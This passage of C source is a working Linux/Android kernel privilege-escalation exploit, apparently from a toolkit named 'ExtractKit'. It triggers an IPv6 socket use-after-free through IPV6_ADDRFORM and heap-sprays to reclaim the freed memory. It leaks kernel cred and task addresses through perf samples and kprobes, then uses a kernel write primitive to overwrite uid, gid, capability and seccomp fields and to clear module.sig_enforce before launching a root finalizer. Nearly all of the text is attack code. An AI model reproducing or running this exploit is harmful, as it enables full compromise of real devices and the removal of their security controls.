	return task;
}

/* One kprobe round fetches both sk (arg1) and sk->inet6.pinet6 at +0x358,
 * cutting child-armed checks from three tracefs round-trips to two.  If the
 * indirect fetch syntax is unavailable on this kernel, fall back to the
 * legacy sk probe + kread64 path (cached in g_pinet6_fetch). */
static int g_pinet6_fetch; /* 0 unknown, 1 supported, -1 unsupported */

static int h_kprobe_tcp_sk_pinet6(int fd, uint64_t *sk_out,
				  uint64_t *pinet6_out)
{
	const char *kp = H_TRACE_ROOT "/kprobe_events";
	char filt[64], path[256];
	uint64_t sk = 0, pinet6 = 0;
	int attempt;

	if (g_pinet6_fetch < 0)
		return -1;
	h_tf_write(kp, "-:kprobes/hgsk\n");
	if (h_tf_write(kp,
		       "p:hgsk tcp_getsockopt sk=$arg1:x64 pn=+0x358($arg1):x64\n") != 0) {
		g_pinet6_fetch = -1;
		return -1;
	}
	snprintf(filt, sizeof(filt), "common_pid == %ld\n", h_tid());
	h_tf_write(H_TRACE_ROOT "/events/kprobes/hgsk/filter", filt);
	h_tf_write(H_TRACE_ROOT "/events/kprobes/hgsk/enable", "1\n");
	for (attempt = 0; attempt < 3 && !sk; attempt++) {
		struct tcp_info info;
		socklen_t len = sizeof(info);
		char *buf;

		h_tf_trunc(H_TRACE_ROOT "/trace");
		h_tf_write(H_TRACE_ROOT "/tracing_on", "1\n");
		memset(&info, 0, sizeof(info));
		(void)getsockopt(fd, IPPROTO_TCP, TCP_INFO, &info, &len);
		usleep(200);
		h_tf_write(H_TRACE_ROOT "/tracing_on", "0\n");
		buf = h_tf_read_all(H_TRACE_ROOT "/trace", NULL);
		if (buf) {
			char *line = strstr(buf, "hgsk:");

			while (line) {
				char *beg = line;

				while (beg > buf && beg[-1] != '\n')
					beg--;
				sk = h_trace_hex(beg, "sk=");
				if (sk) {
					pinet6 = h_trace_hex(beg, "pn=");
					break;
				}
				line = strstr(line + 5, "hgsk:");
			}
			free(buf);
		}
	}
	snprintf(path, sizeof(path),
		 H_TRACE_ROOT "/events/kprobes/hgsk/enable");
	h_tf_write(path, "0\n");
	h_tf_write(kp, "-:hgsk\n");
	if (sk && pinet6)
		g_pinet6_fetch = 1;
	else if (sk && !pinet6)
		g_pinet6_fetch = -1; /* indirect fetch produced no value */
	if (!sk || !pinet6)
		return -1;
	*sk_out = sk;
	*pinet6_out = pinet6;
	return 0;
}

static int h_child_armed(int fd)
{
	uint64_t sk = 0, pinet6 = 0;
	uint64_t addrs[4], vals[4];
	uint64_t addr;

	if (h_kprobe_tcp_sk_pinet6(fd, &sk, &pinet6) != 0) {
		if (h_kprobe_tcp_sk(fd, &sk) != 0 || !sk)
			return -1;
		addr = sk + H_INET_PINET6_OFF;
		if (h_kread64(addr, &pinet6) != 0 || !pinet6)
			return -1;
	}
	addr = pinet6;
	addrs[0] = addr + H_IPV6_FL_LIST_OFF;
	addrs[1] = addr + H_IPV6_OPT_OFF;
	addrs[2] = addr + H_IPV6_PKTOPTIONS_OFF;
	addrs[3] = addr + H_IPV6_RXPMTU_OFF;
	if (h_kread_addrs(addrs, 4, vals) != 0)
		return -1;
	if (vals[2] == g_P + H_FAKE_SKB_OFF && vals[0] == 0 &&
	    vals[1] == 0 && vals[3] == 0)
		return 1;
	return 0;
}

/* One batch scan classifies every remaining child that the spray has armed
 * (pktoptions=P+0xf0 and other stale pinet6 fields zero).  A single kprobe
 * event fetches sk, pinet6, the four pinet6 fields and the child index from
 * arg3 (the getsockopt optname) for all children in one trace read.  If the
 * nested deref is unsupported or produces no usable lines, fall back to the
 * per-child h_child_armed() loop (g_armed_scan_ok stays 0). */
static int g_armed_idx[H_MAXPAIRS];
static int g_armed_n;
static int g_armed_pos;
static int g_armed_scan_ok;
static uint64_t g_sc_pn[H_MAXPAIRS];
static uint64_t g_sc_fl[H_MAXPAIRS];
static uint64_t g_sc_opt[H_MAXPAIRS];
static uint64_t g_sc_pk[H_MAXPAIRS];
static uint64_t g_sc_rx[H_MAXPAIRS];
static unsigned char g_sc_seen[H_MAXPAIRS];

static int h_scan_armed_children(int start)
{
	const char *kp = H_TRACE_ROOT "/kprobe_events";
	char filt[64], path[256];
	const char *spec =
		"p:hgsk tcp_getsockopt sk=$arg1:x64 pn=+0x358($arg1):x64 "
		"fl=+0x68(+0x358($arg1)):x64 opt=+0x70(+0x358($arg1)):x64 "
		"pk=+0x78(+0x358($arg1)):x64 rx=+0x80(+0x358($arg1)):x64 "
		"idx=$arg3:x32\n";
	char *buf = NULL;
	unsigned char dummy[4096];
	uint64_t t0 = h_now_ms();
	int i, calls = 0, lines = 0, valid = 0;

	h_tf_write(kp, "-:kprobes/hgsk\n");
	if (h_tf_write(kp, spec) != 0) {
		g_armed_scan_ok = -1;
		hlog("ARMED_SCAN_FAIL add_event errno=%d", errno);
		return -1;
	}
	snprintf(filt, sizeof(filt), "common_pid == %ld\n", h_tid());
	h_tf_write(H_TRACE_ROOT "/events/kprobes/hgsk/filter", filt);
	h_tf_write(H_TRACE_ROOT "/events/kprobes/hgsk/enable", "1\n");
	memset(g_sc_seen, 0, sizeof(g_sc_seen));
	h_tf_trunc(H_TRACE_ROOT "/trace");
	h_tf_write(H_TRACE_ROOT "/tracing_on", "1\n");
	for (i = start; i < g_npairs; i++) {
		socklen_t dlen = sizeof(dummy);

		if (g_children[i] < 0)
			continue;
		memset(dummy, 0, sizeof(dummy));
		(void)getsockopt(g_children[i], IPPROTO_TCP, i, dummy, &dlen);
		calls++;
	}
	usleep(200);
	h_tf_write(H_TRACE_ROOT "/tracing_on", "0\n");
	buf = h_tf_read_all(H_TRACE_ROOT "/trace", NULL);
	if (buf != NULL) {
		char *line = strstr(buf, "hgsk:");

		while (line) {
			char *beg = line;
			unsigned long idx;
			int complete = 1;

			while (beg > buf && beg[-1] != '\n')
				beg--;
			if (!strstr(beg, "idx=") || !strstr(beg, "pn=") ||
			    !strstr(beg, "fl=") || !strstr(beg, "opt=") ||
			    !strstr(beg, "pk=") || !strstr(beg, "rx=")) {
				complete = 0;
			} else {
				idx = (unsigned long)h_trace_hex(beg, "idx=");
				if (idx < (unsigned long)start ||
				    idx >= (unsigned long)g_npairs ||
				    g_children[idx] < 0) {
					complete = 0;
				} else {
					g_sc_pn[idx] = h_trace_hex(beg, "pn=");
					g_sc_fl[idx] = h_trace_hex(beg, "fl=");
					g_sc_opt[idx] = h_trace_hex(beg, "opt=");
					g_sc_pk[idx] = h_trace_hex(beg, "pk=");
					g_sc_rx[idx] = h_trace_hex(beg, "rx=");
					g_sc_seen[idx] = 1;
				}
			}
			valid += complete;
			lines++;
			line = strstr(line + 5, "hgsk:");
		}
	}
	snprintf(path, sizeof(path),
		 H_TRACE_ROOT "/events/kprobes/hgsk/enable");
	h_tf_write(path, "0\n");
	h_tf_write(kp, "-:hgsk\n");
	if (buf)
		free(buf);
	if (calls == 0 || lines != calls || valid != calls) {
		g_armed_scan_ok = -1;
		hlog("ARMED_SCAN_FAIL calls=%d lines=%d valid=%d",
		     calls, lines, valid);
		return -1;
	}
	g_armed_n = 0;
	for (i = start; i < g_npairs; i++) {
		int j, dup = 0;

		if (!g_sc_seen[i])
			continue;
		if (g_sc_pk[i] != g_P + H_FAKE_SKB_OFF ||
		    g_sc_fl[i] != 0 || g_sc_opt[i] != 0 ||
		    g_sc_rx[i] != 0 || g_sc_pn[i] == 0)
			continue;
		for (j = 0; j < g_armed_n; j++)
			if (g_sc_pn[g_armed_idx[j]] == g_sc_pn[i])
				dup = 1;
		if (!dup && g_armed_n < H_MAXPAIRS)
			g_armed_idx[g_armed_n++] = i;
	}
	if (g_armed_n == 0) {
		g_armed_scan_ok = -1;
		hlog("ARMED_SCAN_EMPTY calls=%d", calls);
		return -1;
	}
	g_armed_scan_ok = 1;
	g_armed_pos = 0;
	hlog("ARMED_SCAN total=%d armed=%d cost=%llums",
	     calls, g_armed_n, (unsigned long long)(h_now_ms() - t0));
	return 0;
}

enum h_stat_field {
	HF_UID = 1, HF_EUID, HF_SUID, HF_FSUID,
	HF_GID, HF_EGID, HF_SGID, HF_FSGID,
	HF_CAP_PRM0, HF_CAP_PRM1, HF_CAP_EFF0, HF_CAP_EFF1,
	HF_CAP_BND0, HF_CAP_BND1, HF_SECCOMP, HF_SECUREBITS
};

struct h_self_stat {
	uint32_t uid, euid, suid, fsuid;
	uint32_t gid, egid, sgid, fsgid;
	uint32_t cap_prm0, cap_prm1, cap_eff0, cap_eff1;
	uint32_t cap_bnd0, cap_bnd1, seccomp;
};

static int h_get_self_stat(struct h_self_stat *s)
{
	FILE *f = fopen("/proc/self/status", "r");
	char line[256];
	int got_uid = 0, got_gid = 0, got_prm = 0, got_eff = 0, got_bnd = 0;

	if (!f)
		return -1;
	memset(s, 0, sizeof(*s));
	while (fgets(line, sizeof(line), f)) {
		unsigned long long v;

		if (!strncmp(line, "Uid:", 4)) {
			if (sscanf(line, "Uid: %u %u %u %u", &s->uid,
				   &s->euid, &s->suid, &s->fsuid) == 4)
				got_uid = 1;
		} else if (!strncmp(line, "Gid:", 4)) {
			if (sscanf(line, "Gid: %u %u %u %u", &s->gid,
				   &s->egid, &s->sgid, &s->fsgid) == 4)
				got_gid = 1;
		} else if (!strncmp(line, "CapPrm:", 7)) {
			if (sscanf(line, "CapPrm: %llx", &v) == 1) {
				s->cap_prm0 = (uint32_t)v;
				s->cap_prm1 = (uint32_t)(v >> 32);
				got_prm = 1;
			}
		} else if (!strncmp(line, "CapEff:", 7)) {
			if (sscanf(line, "CapEff: %llx", &v) == 1) {
				s->cap_eff0 = (uint32_t)v;
				s->cap_eff1 = (uint32_t)(v >> 32);
				got_eff = 1;
			}
		} else if (!strncmp(line, "CapBnd:", 7)) {
			if (sscanf(line, "CapBnd: %llx", &v) == 1) {
				s->cap_bnd0 = (uint32_t)v;
				s->cap_bnd1 = (uint32_t)(v >> 32);
				got_bnd = 1;
			}
		} else if (!strncmp(line, "Seccomp:", 8)) {
			(void)sscanf(line, "Seccomp: %u", &s->seccomp);
		}
	}
	fclose(f);
	return (got_uid && got_gid && got_prm && got_eff && got_bnd) ? 0 : -1;
}

static int h_get_stat_field(void *ctx, uint32_t *out)
{
	int field = (int)(intptr_t)ctx;
	struct h_self_stat s;

	if (field == HF_SECUREBITS) {
		long r = prctl(PR_GET_SECUREBITS, 0, 0, 0, 0);

		if (r < 0)
			return -1;
		*out = (uint32_t)r;
		return 0;
	}
	if (h_get_self_stat(&s) != 0)
		return -1;
	switch (field) {
	case HF_UID: *out = s.uid; break;
	case HF_EUID: *out = s.euid; break;
	case HF_SUID: *out = s.suid; break;
	case HF_FSUID: *out = s.fsuid; break;
	case HF_GID: *out = s.gid; break;
	case HF_EGID: *out = s.egid; break;
	case HF_SGID: *out = s.sgid; break;
	case HF_FSGID: *out = s.fsgid; break;
	case HF_CAP_PRM0: *out = s.cap_prm0; break;
	case HF_CAP_PRM1: *out = s.cap_prm1; break;
	case HF_CAP_EFF0: *out = s.cap_eff0; break;
	case HF_CAP_EFF1: *out = s.cap_eff1; break;
	case HF_CAP_BND0: *out = s.cap_bnd0; break;
	case HF_CAP_BND1: *out = s.cap_bnd1; break;
	case HF_SECCOMP: *out = s.seccomp; break;
	default: return -1;
	}
	return 0;
}

#define H_WSTAT(t, w, n, f) \
	h_write32_verified_get((t), (w), (n), h_get_stat_field, \
			       (void *)(intptr_t)(f), NULL)

static int h_take_armed_child(int *idx_out)
{
	if (g_armed_scan_ok == 1) {
		while (g_armed_pos < g_armed_n) {
			int idx = g_armed_idx[g_armed_pos++];

			if (idx < 0 || idx >= g_npairs ||
			    g_children[idx] < 0)
				continue;
			if (idx + 1 > g_ci)
				g_ci = idx + 1;
			*idx_out = idx;
			return 1;
		}
		return 0;
	}
	while (g_ci < g_npairs) {
		int idx = g_ci++;
		int armed;

		if (g_children[idx] < 0)
			continue;
		armed = h_child_armed(g_children[idx]);
		if (armed < 0) {
			hlog("CHILD_ARMED_FAIL idx=%d", idx);
			return -1;
		}
		if (armed) {
			*idx_out = idx;
			return 1;
		}
	}
	return 0;
}

static int h_write32_verified_get(uint64_t target, uint32_t want,
				  const char *name,
				  int (*get)(void *, uint32_t *), void *ctx,
				  const uint32_t *cur_hint)
{
	uint32_t cur = 0, delta;
	int got_cur = 0;

	if (cur_hint != NULL) {
		cur = *cur_hint;
		got_cur = 1;
	} else if (get != NULL && get(ctx, &cur) == 0) {
		got_cur = 1;
	}
	if (!got_cur) {
		uint64_t v = 0;

		if (h_kread64(target, &v) != 0) {
			hlog("KREAD_FAIL %s", name);
			return -1;
		}
		cur = (uint32_t)v;
	}
	if (cur == want) {
		hlog("WRITE %s ALREADY %08x", name, cur);
		return 0;
	}
	delta = cur - want;
	hlog("WRITE %s target=0x%llx cur=%08x want=%08x delta=%08x",
	     name, (unsigned long long)target, cur, want, delta);
	h_build_fake_skb(target, delta);
	while (1) {
		int idx, t;

		idx = 0;
		t = h_take_armed_child(&idx);
		if (t < 0) {
			hlog("CHILD_ARMED_FAIL %s", name);
			return -1;
		}
		if (t == 0)
			break;
		h_close_child(idx);
		for (t = 0; t < 20; t++) {
			uint32_t nv = 0;
			int ok = 0;

			if (get != NULL && get(ctx, &nv) == 0) {
				ok = (nv == want);
			} else {
				uint64_t v = 0;

				if (h_kread64(target, &v) == 0)
					ok = ((uint32_t)v == want);
			}
			if (ok) {
				hlog("WRITE %s OK idx=%d val=%08x",
				     name, idx, want);
				return 0;
			}
			usleep(2000);
		}
		hlog("WRITE %s ARMED_NO_WRITE idx=%d", name, idx);
		return -1;
	}
	hlog("WRITE %s NO_ARMED_CHILD", name);
	return -1;
}

static int h_write32_verified(uint64_t target, uint32_t want, const char *name)
{
	return h_write32_verified_get(target, want, name, NULL, NULL, NULL);
}

/*
 * 9.769: module.sig_enforce is optional at runtime.  Parameter absent/unreadable
 * or already zero: skip.  Otherwise try normal sysfs first, then resolve the
 * symbol from the full symbol table or live kallsyms (never a chain profile or
 * compiled address) and clear the low 32-bit bool with this chain's verified
 * 32-bit decrement primitive.  Refuse the finalizer handoff unless both the
 * kernel readback and sysfs report zero.
 */
static void h_self_clear_sig_enforce(void)
{
	int st = -1, after = -1;
	unsigned long long target_ull = 0;
	uint64_t v = 0;

	if (ek_sig_enforce_state(&st) != 0) {
		hlog("SIGCLEAR=skipped_absent");
		return;
	}
	if (st == 0) {
		hlog("SIGCLEAR=already_zero");
		return;
	}
	if (ek_sig_enforce_sysfs_try() == 0) {
		hlog("SIGCLEAR=off_sysfs readback=0");
		return;
	}
	if (ek_runtime_target("sig_enforce", g_slide, &target_ull) != 1) {
		hlog("SIGCLEAR=skipped_no_symbol state=%d", st);
		return;
	}
	hlog("SIGCLEAR=primitive state=%d target=0x%llx", st, target_ull);
	if (h_write32_verified((uint64_t)target_ull, 0, "sig_enforce") != 0)
		h_park("sigclear_write_fail");
	if (h_kread64((uint64_t)target_ull, &v) != 0 ||
	    (uint32_t)v != 0 ||
	    ek_sig_enforce_state(&after) != 0 || after != 0) {
		hlog("SIGCLEAR=failed state=%d raw=0x%llx", after,
		     (unsigned long long)v);
		h_park("sigclear_readback_fail");
	}
	hlog("SIGCLEAR=off_primitive readback=0");
}

/* --------------- perf cred/task sample leak --------------- */

static void h_ring_copy(char *dst, const char *ring, size_t ring_sz,
			uint64_t off, size_t len)
{
	size_t o = (size_t)(off % ring_sz);

	if (o + len <= ring_sz) {
		memcpy(dst, ring + o, len);
	} else {
		size_t n = ring_sz - o;

		memcpy(dst, ring + o, n);
		memcpy(dst + n, ring, len - n);
	}
}

static int h_perf_leak(uint64_t slide, uint64_t *out_cred,
		       uint64_t *task_cands, int *task_cand_n)
{
	struct perf_event_attr a;
	struct perf_event_mmap_page *meta;
	char *ring;
	size_t pg, data_sz;
	void *map;
	int fd;
	uint64_t mask = ((uint64_t)1 << 33) - 1;
	uint64_t getuid_addr = slide + H_SYM_GETUID;
	uint64_t cand = 0;
	int hits = 0;
	uint64_t deadline = h_now_ms() + 8000ULL;
	uint64_t last_print = 0;

	memset(&a, 0, sizeof(a));
	a.size = sizeof(a);
	a.type = PERF_TYPE_HARDWARE;
	a.config = PERF_COUNT_HW_CPU_CYCLES;
	a.exclude_kernel = 0;
	a.exclude_callchain_kernel = 0;
	a.sample_period = 30000;
	a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
	a.sample_regs_intr = mask;
	a.wakeup_events = 1;
	fd = (int)syscall(SYS_perf_event_open, &a, 0, -1, -1, 0);
	if (fd < 0) {
		hlog("PERF_OPEN_FAIL errno=%d (%s)", errno, strerror(errno));
		return -1;
	}
	pg = (size_t)sysconf(_SC_PAGESIZE);
	data_sz = 16 * pg;
	map = mmap(NULL, pg + data_sz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
	if (map == MAP_FAILED) {
		hlog("PERF_MMAP_FAIL errno=%d", errno);
		close(fd);
		return -1;
	}
	meta = map;
	ring = (char *)map + pg;
	while (hits < 3 && h_now_ms() < deadline) {
		int i;
		uint64_t head, tail;

		for (i = 0; i < 4000; i++)
			(void)syscall(SYS_getuid);
		head = meta->data_head;
		__sync_synchronize();
		tail = meta->data_tail;
		while (tail < head) {
			struct perf_event_header hdr;
			unsigned char rec[4096];

			h_ring_copy((char *)&hdr, ring, data_sz, tail,
				    sizeof(hdr));
			if (hdr.size < sizeof(hdr) || hdr.size > sizeof(rec))
				break;
			h_ring_copy((char *)rec, ring, data_sz, tail, hdr.size);
			if (hdr.type == PERF_RECORD_SAMPLE) {
				unsigned char *p = rec + sizeof(hdr);
				unsigned char *end = rec + hdr.size;
				uint64_t ip = 0, abi = 0, regs[33];
				int k;

				if (p + 8 > end)
					goto next;
				memcpy(&ip, p, 8);
				p += 8;
				if (p + 8 > end)
					goto next;
				memcpy(&abi, p, 8);
				p += 8;
				(void)abi;
				if (p + (size_t)33 * 8 > end)
					goto next;
				for (k = 0; k < 33; k++) {
					memcpy(&regs[k], p, 8);
					p += 8;
				}
				if (ip == getuid_addr + 0x0c ||
				    ip == getuid_addr + 0x10) {
					uint64_t v = regs[8];

					if (v >= H_HEAP_VA_MIN &&
					    v < H_HEAP_VA_MAX &&
					    ((v & 0xfffUL) % 192U) == 0) {
						if (hits == 0)
							cand = v;
						if (v == cand)
							hits++;
					}
				} else if (ip == getuid_addr + 0x04 ||
					   ip == getuid_addr + 0x08) {
					uint64_t v = regs[8];
					int j, seen = 0;

					if (v >= H_HEAP_VA_MIN &&
					    v < H_HEAP_VA_MAX) {
						for (j = 0;
						     j < *task_cand_n; j++)
							if (task_cands[j] == v) {
								seen = 1;
								break;
							}
						if (!seen &&
						    *task_cand_n < 64)
							task_cands[(*task_cand_n)++] = v;
					}
				}
next:
				;
			}
			tail += hdr.size;
		}
		meta->data_tail = tail;
		if (h_now_ms() - last_print > 1000) {
			last_print = h_now_ms();
			hlog("PERF_PROGRESS hits=%d task_cands=%d",
			     hits, *task_cand_n);
		}
	}
	munmap(map, pg + data_sz);
	close(fd);
	if (hits < 3) {
		hlog("PERF_CRED_FAIL hits=%d", hits);
		return -1;
	}
	*out_cred = cand;
	hlog("PERF_CRED_OK cred=0x%llx hits=%d task_cands=%d",
	     (unsigned long long)cand, hits, *task_cand_n);
	return 0;
}

static uint64_t h_find_task_walk(uint64_t slide, uint64_t cred)
{
	uint64_t head_link = slide + H_SYM_INIT_TASK + H_TASK_TASKS_OFF;
	uint64_t next = 0, first = 0;
	int limit;

	if (h_kread64(head_link, &next) != 0)
		return 0;
	first = next;
	for (limit = 0; limit < 20000 && next && next != head_link; limit++) {
		uint64_t task = next - H_TASK_TASKS_OFF;
		uint64_t addrs[3], vals[3];

		addrs[0] = task + H_TASK_TASKS_OFF;
		addrs[1] = task + H_TASK_PID_OFF;
		addrs[2] = task + H_TASK_CRED_OFF;
		if (h_kread_addrs(addrs, 3, vals) != 0)
			return 0;
		if (vals[2] == cred &&
		    (uint32_t)vals[1] == (uint32_t)getpid()) {
			hlog("TASK_WALK_OK task=0x%llx pid=%u",
			     (unsigned long long)task, (uint32_t)vals[1]);
			return task;
		}
		next = vals[0];
		if (next == first && limit > 2)
			break;
	}
	return 0;
}

static uint64_t h_find_task(uint64_t slide, uint64_t cred,
			    uint64_t *cands, int ncand)
{
	uint64_t addrs[2], vals[2];
	int i;

	for (i = 0; i < ncand; i++) {
		uint64_t t = cands[i];

		if (t < H_HEAP_VA_MIN || t >= H_HEAP_VA_MAX)
			continue;
		addrs[0] = t + H_TASK_CRED_OFF;
		addrs[1] = t + H_TASK_PID_OFF;
		if (h_kread_addrs(addrs, 2, vals) != 0)
			continue;
		if (vals[0] == cred &&
		    (uint32_t)vals[1] == (uint32_t)getpid()) {
			hlog("TASK_PERF_OK task=0x%llx pid=%u",
			     (unsigned long long)t, (uint32_t)vals[1]);
			return t;
		}
	}
	{
		uint64_t t = h_kprobe_current_task();

		g_task_extra_valid = g_task_extra_valid ? 1 : 0;
		if (t >= H_HEAP_VA_MIN && t < H_HEAP_VA_MAX) {
			int ok = 0;

			if (g_task_extra_valid == 1 &&
			    g_task_kprobe_cred == cred &&
			    g_task_kprobe_pid == (uint32_t)getpid()) {
				ok = 1;
				vals[0] = g_task_kprobe_cred;
				vals[1] = g_task_kprobe_pid;
			} else {
				addrs[0] = t + H_TASK_CRED_OFF;
				addrs[1] = t + H_TASK_PID_OFF;
				if (h_kread_addrs(addrs, 2, vals) == 0 &&
				    vals[0] == cred &&
				    (uint32_t)vals[1] == (uint32_t)getpid())
					ok = 1;
				/* Extra fields came from the same probe only if
				 * the fused form was actually used. */
			}
			if (ok) {
				hlog("TASK_KPROBE_OK task=0x%llx pid=%u%s",
				     (unsigned long long)t, (uint32_t)vals[1],
				     g_task_extra_valid == 1 ? " fused=1" : "");
				return t;
			}
		}
		g_task_extra_valid = 0;
	}
	return h_find_task_walk(slide, cred);
}

static void h_verify_self_status(const char *tag)
{
	FILE *f = fopen("/proc/self/status", "r");
	char line[256];

	if (!f) {
		hlog("%s status open fail errno=%d", tag, errno);
		return;
	}
	while (fgets(line, sizeof(line), f)) {
		if (!strncmp(line, "Uid:", 4) || !strncmp(line, "Gid:", 4) ||
		    !strncmp(line, "Cap", 3) || !strncmp(line, "Seccomp:", 8) ||
		    !strncmp(line, "Seccomp_filters:", 16)) {
			size_t n = strlen(line);

			while (n && (line[n - 1] == '\n' || line[n - 1] == '\r'))
				line[--n] = 0;
			hlog("%s %s", tag, line);
		}
	}
	fclose(f);
}

/* ExtractKit boundary: the privileged engine stops at uid=0 and hands off to
 * the one shared finalizer.  No module, manager or SELinux restore lives here. */
static int h_launch_finalizer(void)
{
	const char *fin = getenv("EK_FINALIZE_SH");
	char slide[32];
	pid_t pid;
	if (!fin || !*fin || access(fin, R_OK) != 0) {
		hlog("FINALIZER_UNAVAILABLE path=%s errno=%d", fin ? fin : "(unset)", errno);
		return -1;
	}
	snprintf(slide, sizeof(slide), "0x%llx", (unsigned long long)g_slide);
	if (setenv("EXTRACTKIT_SLIDE", slide, 1) != 0) {
		hlog("FINALIZER_ENV_FAIL errno=%d", errno);
		return -1;
	}
	pid = fork();
	if (pid < 0) {
		hlog("FINALIZER_FORK_FAIL errno=%d", errno);
		return -1;
	}
	if (pid == 0) {
		(void)signal(SIGHUP, SIG_DFL);
		(void)signal(SIGTERM, SIG_DFL);
		(void)signal(SIGINT, SIG_DFL);
		execl("/system/bin/sh", "sh", fin, (char *)NULL);
		hlog("FINALIZER_EXEC_FAIL path=%s errno=%d", fin, errno);
		_exit(127);
	}
	hlog("FINALIZER_FORKED pid=%d path=%s slide=%s", (int)pid, fin, slide);
	return 0;
}

/* Re-read the real process state before handing over.  SELinux 0 and 1 are
 * both acceptable here; an unreadable value is a park, never a success. */
static void h_report_root_window(void)
{
	int fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
	char b = 0, ce[32] = "unknown";
	FILE *f; char line[256];
	if (fd < 0 || read(fd, &b, 1) != 1) h_park("enforce_unreadable");
	if (fd >= 0) close(fd);
	if ((b != '0' && b != '1') || getuid() != 0 || geteuid() != 0)
		h_park("root_window_unverified");
	f = fopen("/proc/self/status", "r");
	if (!f) h_park("status_unreadable");
	while (fgets(line, sizeof(line), f)) {
		if (!strncmp(line, "CapEff:", 7)) { (void)sscanf(line + 7, "%31s", ce); break; }
	}
	fclose(f);
	dprintf(1, "[+] window verified: uid=0 euid=0 enforce=%c capeff=%s\n", b, ce);
}

__attribute__((noreturn))
void hybrid_143466_run(uint64_t slide, uint64_t P, unsigned char *page)
{
	unsigned short p1[H_MAXPAIRS], p2[H_MAXPAIRS];
	int l1fd[H_MAXPAIRS], c1fd[H_MAXPAIRS], convfd[H_MAXPAIRS];
	int peerfd[H_MAXPAIRS], childfd[H_MAXPAIRS];
	int npairs = 0, i, nspray = 0;
	long base_un, cur_un;
	uint64_t cred = 0, task = 0, task_cands[64];
	int ntask_cands = 0;
	struct h_cap_dat capd[2];

	g_slide = slide;
	g_P = P;
	g_page = page;
	h_open_log();
	hlog("HYB_START pid=%d uid=%d slide=0x%llx P=0x%llx page=%p",
	     (int)getpid(), (int)getuid(), (unsigned long long)slide,
	     (unsigned long long)P, (void *)page);
	h_verify_self_status("START");

	/* spray sockets must exist before freeing TCPv6 parent slabs */
	for (i = 0; i < H_SPRAY_TARGET; i++) {
		int fd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);

		if (fd < 0)
			break;
		g_spray_fds[nspray++] = fd;
	}
	g_spray_n = nspray;
	hlog("SPRAY_SOCKETS n=%d", nspray);
	if (nspray < 1000)
		h_park("few_spray_sockets");

	/* Phase A: all v6 listeners */
	for (i = 0; i < H_K; i++) {
		l1fd[i] = h_make_v6_listener(&p1[i]);
		if (l1fd[i] < 0)
			break;
	}
	npairs = i;
	hlog("PHASE_A listeners=%d", npairs);
	if (npairs < 64)
		h_park("few_listeners");

	/* Phase B: first IPv4 connection -> mapped child (TCPv6) */
	for (i = 0; i < npairs; i++) {
		c1fd[i] = h_connect_v4(p1[i]);
		if (c1fd[i] < 0) {
			npairs = i;
			break;
		}
		convfd[i] = accept(l1fd[i], NULL, NULL);
		if (convfd[i] < 0) {
			npairs = i;
			break;
		}
	}
	hlog("PHASE_B mapped_children=%d", npairs);

	/* Phase C: ADDRFORM -> AF_UNSPEC -> relisten -> stale pinet6 child */
	for (i = 0; i < npairs; i++) {
		struct sockaddr sa, sin;
		struct sockaddr_in b4;
		socklen_t sl = sizeof(b4);
		struct linger lg = { 1, 0 };
		int family = AF_INET, one = 1;
		unsigned short port2;

		if (setsockopt(convfd[i], IPPROTO_IPV6, IPV6_ADDRFORM,
			       &family, sizeof(family)) < 0)
			break;
		memset(&sa, 0, sizeof(sa));
		sa.sa_family = AF_UNSPEC;
		if (connect(convfd[i], &sa, sizeof(sa)) < 0 &&
		    errno != EAFNOSUPPORT)
			break;
		(void)setsockopt(convfd[i], SOL_SOCKET, SO_REUSEADDR, &one,
				 sizeof(one));
		memset(&b4, 0, sizeof(b4));
		b4.sin_family = AF_INET;
		b4.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
		if (bind(convfd[i], (struct sockaddr *)&b4, sizeof(b4)) < 0 ||
		    listen(convfd[i], 8) < 0 ||
		    getsockname(convfd[i], &sin, &sl) < 0)
			break;
		port2 = ntohs(((struct sockaddr_in *)&sin)->sin_port);
		close(c1fd[i]);
		c1fd[i] = -1;
		peerfd[i] = h_connect_v4(port2);
		if (peerfd[i] < 0)
			break;
		childfd[i] = accept(convfd[i], NULL, NULL);
		if (childfd[i] < 0)
			break;
		(void)setsockopt(childfd[i], SOL_SOCKET, SO_LINGER, &lg,
				 sizeof(lg));
	}
	npairs = i;
	g_npairs = npairs;
	g_ci = 0;
	for (i = 0; i < H_MAXPAIRS; i++)
		g_children[i] = i < npairs ? childfd[i] : -1;
	g_children_ready = 1;
	if (npairs < 64)
		h_park("phase_c_failed");
	hlog("PHASE_C pairs=%d", npairs);

	base_un = h_meminfo_kb("SUnreclaim");
	{
		char cc[96];

		h_corectl_brief(cc, sizeof(cc));
		hlog("MEM_BEFORE_CLOSE SUnreclaim=%ld Slab=%ld MemFree=%ld cpu=%d corectl=%s",
		     base_un, h_meminfo_kb("Slab"), h_meminfo_kb("MemFree"),
		     sched_getcpu(), cc);
	}

	for (i = 0; i < npairs; i++) {
		if (l1fd[i] >= 0)
			close(l1fd[i]);
	}
	for (i = 0; i < npairs; i++) {
		if (convfd[i] >= 0)
			close(convfd[i]);
	}
	hlog("PARENTS_CLOSED pairs=%d wait_rcu", npairs);

	cur_un = base_un;
	{
		char cc_prev[96], cc_now[96];
		int waited = 0;

		h_corectl_brief(cc_prev, sizeof(cc_prev));
		for (i = 0; i < 40; i++) {
			long now_un;

			usleep(20000);
			waited += 20;
			now_un = h_meminfo_kb("SUnreclaim");
			if (base_un >= 0 && now_un >= 0)
				cur_un = now_un;
			h_corectl_brief(cc_now, sizeof(cc_now));
			if (strcmp(cc_now, cc_prev) != 0) {
				hlog("CORECTL tag=rcu t=%dms %s", waited, cc_now);
				snprintf(cc_prev, sizeof(cc_prev), "%s", cc_now);
			}
			if (base_un >= 0 && now_un >= 0 && waited >= 100 &&
			    base_un - now_un >= 1000)
				break;
			if (waited >= 800)
				break;
		}
		hlog("MEM_AFTER_RCU t=%dms SUnreclaim=%ld drop=%ld cpu=%d corectl=%s",
		     waited, cur_un, base_un >= 0 ? base_un - cur_un : -1,
		     sched_getcpu(), cc_prev);
	}

	/* Reclaim freed TCPv6 order-3 pages as kmalloc-2k txoptions */
	h_build_spray_buf(P + H_FAKE_SKB_OFF);
	{
		pthread_t th[H_SPRAY_THREADS];
		int p1 = (int)((unsigned int)nspray * 4U / 7U);
		int p2 = (int)((unsigned int)nspray * 6U / 7U);
